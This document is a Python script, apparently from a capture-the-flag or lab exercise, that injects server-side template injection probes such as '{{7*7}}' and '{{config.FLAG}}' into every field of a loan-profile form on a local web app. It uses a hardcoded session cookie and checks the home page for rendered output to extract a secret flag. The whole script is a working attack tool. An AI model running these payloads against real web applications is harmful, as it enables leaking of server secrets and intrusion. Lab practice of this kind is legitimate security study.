import requests
import re

TARGET = "http://127.0.0.1:32789"
PROFILE_URL = TARGET + "/profile"
HOME_URL = TARGET + "/home"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "name": "John",
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

def submit_and_check_home(field_name, field_value):
    """Submit payload to a specific field, follow redirect, check /home for rendered output"""
    data = BASE_DATA.copy()
    data[field_name] = field_value
    try:
        r1 = requests.post(PROFILE_URL, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        status = r1.status_code
        if status == 302:
            r2 = requests.get(HOME_URL, cookies=COOKIE, timeout=10)
            body = r2.text
            # Check for rendered SSTI (49 without {{)
            has_49 = "49" in body and "{{" not in body
            # Extract Welcome message
            m = re.search(r'Welcome\s+(.+?)\s+Doe', body)
            welcome = m.group(1) if m else "NO_MATCH"
            # Also check full body for any rendered expression
            return status, len(body), has_49, welcome, body[:500]
        else:
            return status, len(r1.text), False, "", r1.text[:500]
    except Exception as e:
        return None, None, False, "", str(e)

# Test SSTI probes on different fields
FIELDS = ["email", "lastname", "loan_amount", "loan_term_months", "monthly_payment"]
PROBES = [
    ("calc", "{{7*7}}"),
    ("config_flag", "{{config.FLAG}}"),
    ("self_class", "{{self.__class__}}"),
    ("lipsum", "{{lipsum}}"),
    ("request_url", "{{request.url}}"),
    ("if_true", "{% if 1==1 %}RENDERED{% endif %}"),
    ("for_loop", "{% for i in [1,2,3] %}{{i}}{% endfor %}"),
]

print("[*] Testing SSTI rendering on all /profile fields...")
print(f"{'Field':<20} {'Probe':<15} {'Status':<8} {'Len':<8} {'Has49':<8} {'Home Content Snippet'}")
print("-" * 120)

for field in FIELDS:
    for probe_name, probe_val in PROBES:
        status, length, has_49, welcome, snippet = submit_and_check_home(field, probe_val)
        # Truncate snippet for display
        disp_snippet = snippet.replace('\n', ' ')[:80] if snippet else ""
        print(f"{field:<20} {probe_name:<15} {str(status):<8} {str(length):<8} {str(has_49):<8} {disp_snippet}")
        
        if has_49 or (welcome != "NO_MATCH" and welcome != "John" and "{{" not in welcome):
            print(f"\n  [!!!] POSSIBLE RENDER DETECTED!")
            print(f"  Field={field}, Probe={probe_name}, Value={probe_val}")
            print(f"  Welcome='{welcome}'")
            print(f"  Full snippet: {snippet[:300]}\n")

# Special test: submit config.FLAG via email and check if it appears rendered anywhere
print("\n[*] Deep check: config.FLAG via each field...")
for field in FIELDS:
    status, length, has_49, welcome, snippet = submit_and_check_home(field, "{{config.FLAG}}")
    # Check if the literal string "{{config.FLAG}}" appears (not rendered) vs actual flag value
    literal_echo = "{{config.FLAG}}" in snippet or "{{config.FLAG}}" in welcome
    print(f"  {field:<20} -> status={status}, literal_echo={literal_echo}, welcome='{welcome[:50]}'")
    if not literal_echo and welcome != "John" and welcome != "NO_MATCH":
        print(f"    [!!!] NON-LITERAL OUTPUT: '{welcome}'")

print("\n[*] Done.")
